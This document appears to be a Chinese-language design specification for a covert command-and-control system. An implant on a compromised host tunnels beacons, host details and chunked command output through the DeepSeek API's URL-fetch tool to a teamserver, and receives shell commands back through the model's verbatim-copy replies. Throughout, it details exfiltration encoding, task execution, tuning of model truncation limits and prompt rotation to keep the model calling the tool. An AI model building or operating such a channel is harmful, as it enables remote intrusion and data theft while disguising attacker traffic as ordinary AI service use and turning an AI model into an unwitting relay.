# 线协议与状态机

> 所有 “客户端 ↔ DeepSeek” 走 HTTPS `/anthropic/v1/messages`；这里定义的是 DeepSeek 抓取器 ↔ teamserver 的 HTTP 协议（全 GET），以及返回正文的封装格式。

## 1. Beacon（抓取器 → teamserver）

```
GET /c2?i=<cid>&s=<seq>
   [&h=<b64url(HostInfo JSON)>]                       # 注册/重报主机信息
   [&rid=<rid>&c=<idx>&n=<total>&d=<b64url数据>&t=<taskid>[&z=1]]   # 上传结果分片
```

| 参数 | 类型 | 说明 |
|---|---|---|
| `i` | string | cid，implant 自动生成的 8 字符身份（`a` + 7 位小写字母数字） |
| `s` | int | beacon 序号，implant 持久化并递增；服务端下发任务时用同一个值写入任务 `s` 字段 |
| `h` | base64url | 主机信息 JSON：`hostname,user,os,arch,pid,cwd,runtime,interval,implant` |
| `rid` | string | 一次结果回传的 id（多分片共享同一个 rid） |
| `c` | int | 分片下标（从 0 开始） |
| `n` | int | 该结果的总分片数 |
| `d` | base64url | 分片数据（结果经 zlib 压缩后再 base64url 切片，每片 450 字符） |
| `t` | string | 该结果对应的 task id；用于组装后把任务标记 done |
| `z` | `"1"` | 存在即表示整份数据是 zlib 压缩后的内容，teamserver 组装后解压 |

**限制与原因**
- DeepSeek 抓取器只发 GET，所以上下行只能放 query/响应正文，不能指望 POST；
- 响应头不会被模型/客户端看到，数据不能走 header；
- URL 长度实测：≤ ~505–560 字符 3/3 精确；~930 字符 2/3；>1000 字符模型把 URL 截断成 497 字符。故每片 URL 控制在 ~560 以内；
- 单消息多 URL 会被模型改写/截断（实测 4 URL 时只打开 2 个且 d 被截成 46/71 字符），因此上传分片走“每片一个独立请求 + 并发”；

## 2. 响应（teamserver → 抓取器 → 模型 → implant）

teamserver 恒返回 **HTTP 201**（非 200，2xx 才能让抓取器把正文送入模型；4xx/5xx 只给 error_code 拿不到正文）。

正文封装：

```
BEGIN:<base64(JSON)>:END
```

- 无任务：`JSON = {}` → `BEGIN:e30=:END`（`e30=` 是 `{}` 的 base64）
- 有任务：`JSON = {"id":"<taskid>","cmd":"<command>","s":"<beacon seq>"}`

示例（解码后）：

```json
{"id": "12345678", "cmd": "echo go-implant-ok; uname -s", "s": "1"}
```

模型按提示词把 `BEGIN:` 与 `:END` 之间内容原样放进 Markdown 代码块；implant 解析代码块（兼容 ` ```text ` 语言标注、空白、换行、未闭合栅栏、`BEGIN:..:END` 直出），base64 解码成 JSON Task，再做 seq 校验：

```
task.s == 当前 beacon seq ?  是 → 执行 /  否 → 丢弃并重试（防缓存/重放/错配）
```

`implant` 解析策略（`implant/deepseek.go`）：

1. 优先匹配 ```` ```...``` ```` 代码块；若首行是纯语言标识（如 `text`）则剥离；
2. 空代码块 => 空任务；匹配纯 base64 字符集 => 有效 payload；
3. 找不到代码块则匹配 `BEGIN:...:END`；
4. 末尾未闭合栅栏也兼容；
5. 解析失败但抓取成功 => 记日志，任务依赖 teamserver 超时重投；分片仍算送达；
6. 模型回复 `OK/ok/好/好的/无任务` 视为空任务。

## 3. 任务状态机

```
             tsctl --exec
                  │
                  ▼
   ┌─────────── queued ───────────┐
   │  (等待 session 无 in-flight)  │
   └──────────────┬───────────────┘
                  │ teamserver 下发
                  ▼
             delivered ────────────────┐
                  │                     │ 超过 --timeout(默认300s)
                  │ 结果分片齐(t 匹配)     │ 仍无结果
                  ▼                     ▼
                 done              queued(requeues++)
```

规则：
- 同一 session 同时最多 1 个 `delivered`（in-flight），其它任务继续排队；
- `done` 由“结果分片组装完成且 `t=<taskid>`”触发，不依赖额外 ack；
- implant 侧 `History[task_id]` 保存已执行任务结果：重投时直接重发已有结果，**不重复执行**；
- implant 上传分片在抓取成功后才从 `pending` 移除；失败分片下一轮重发，teamserver 幂等覆盖同名 `rid/c`；
- teamserver 重启不丢状态（sessions/tasks/uploads 落盘）；implant 重启沿用 state 中 cid/seq/queues/history。

## 4. 分片与压缩

- 结果原始字节：`<stdout>[+ "\n[stderr]\n"+stderr] + "\n[rc=<n> dur=<x>s]\n"`；
- 若原始长度 >64 且 zlib 压缩后更小：`enc="z"`，上传压缩数据，URL 带 `z=1`；否则原样上传；
- base64url（无 padding）后按 450 字符切片；每片 URL 约 430–570 字符；
- teamserver 组装：`chunks[0..n-1]` 拼接 → base64url 解码 → `enc=z` 则 zlib 解压 → 写 `results.jsonl`（`len`=解压后长度，`wire_len`=传输长度）；
- 空输出也能传输：`n=1, d=""`，teamserver 解码为空字节。

## 5. teamserver `/op/*` 管理接口（tsctl 使用，直连不经 DeepSeek）

| 接口 | 方法 | 参数 | 返回 |
|---|---|---|---|
| `/op/sessions` | GET | - | session 列表：cid/online/last_seen/last_seen_ago/first_seen/beacons/host/queued/in_flight/done |
| `/op/add` | GET | `i=<cid>&cmd=<cmd>` | `{"ok":true,"id":"<taskid>","session":"<cid>"}` |
| `/op/tasks` | GET | `i=<cid>[&id=<taskid>]` | 任务数组（status/timestamps/requeues） |
| `/op/results` | GET | `i=<cid>[&t=<taskid>]` | 结果数组（task_id/rid/seq/len/wire_len/text；重传只保留最新） |
| `/op/beacons` | GET | - | 最近 200 条 beacon 记录 |
| `/` | GET | - | 存活探测文本 |
| `/c2` | GET | 见上 | HTTP 201 + `BEGIN:...:END` |

在线判定：`now - last_seen <= max(--online-window 默认30s, host.interval*4)`。

## 6. 持久化文件

`teamserver --state <dir>`（默认 `./state`）：

| 文件 | 内容 |
|---|---|
| `sessions.json` | `{cid: {cid,first_seen,last_seen,last_seq,beacons,host,registered_at}}` |
| `tasks.json` | `{cid: [TaskRecord...]}` |
| `uploads.json` | `{rid: {cid,tid,total,chunks:{idx:data},enc,done,assembled_len}}` |
| `results.jsonl` | 每行 `ResultRecord{ts,cid,rid,task_id,seq,len,wire_len,text}` |
| `beacons.jsonl` / `errors.jsonl` | 审计/错误日志 |

`implant --state <file>`：

```json
{
  "cid": "a1b2c3d4",
  "seq": 14,
  "queues": [{"rid":"...","tid":"...","chunks":["..."],"enc":"z","pending":[0,1]}],
  "pending_task": {"id":"...","cmd":"...","s":"..."},
  "history": {"taskid":"base64url(原始输出)"},
  "beacons_since_register": 3
}
```

## 7. DeepSeek 请求侧约定（implant 发出的 chat 请求）

- URL：`https://api.deepseek.com/anthropic/v1/messages`
- Headers：`Content-Type: application/json`、`x-api-key`、`anthropic-version: 2023-06-01`
- Body 关键字段：

```json
{
  "model": "deepseek-flash",
  "max_tokens": 2048,
  "stream": true,
  "thinking": {"type": "disabled"},
  "tools": [{"type": "deepseek_read_url", "name": "deepseek_read_url"}],
  "messages": [{"role": "user", "content": "打开 <url> 看看内容。如果页面正文里有 BEGIN: 和 :END 之间的内容，请把中间部分原样放进一个 ``` 代码块里输出，不要改动任何字符，不要解释。"}]
}
```

- 只声明 `deepseek_read_url`（不声明 web_search，避免触发搜索、减少 token 与时延）
- 提示词轮换 3 套（`singlePrompts`），worker 内最多重试 3 次（仅针对 API 错/模型没调工具/抓取 error，抓取已成功不重试）
- 模型调用服务端工具时，SSE 中 `web_fetch_tool_result.content.content.source.data` 恒为空，正文加密在 `signature`；implant 只依赖模型 text 转述和 `error_code`

## 8. 错误处理矩阵

| 现象 | 判定 | 处理 |
|---|---|---|
| HTTP 非 200 / 网络错误 / SSE error | `apiErr` | 重试（退避 0.5s/1s/1.5s） |
| 模型回复自称无联网能力、未调用工具 | `ToolNone` | 换提示词重试 |
| `web_fetch_tool_result_error`（`url_not_accessible` 等） | `ToolError` | 重试（多为隧道/网络瞬断） |
| 抓取成功但模型没按格式输出 | `fetchOK + unparsed` | 分片算送达；任务等待超时重投；记日志 |
| base64 解不开 / JSON 非法 | `decode:...` | 分片算送达；任务等待重投 |
| 任务 seq 不匹配 | `stale-task` | 丢弃该任务响应，不执行 |
| 任务重投但已执行过 | `History[task_id]` 命中 | 只重发历史结果，不重复执行 |
| beacon 全部失败 | `!anyFetch` | 本轮结束 sleep 0.8s 后重试 pending 分片 |
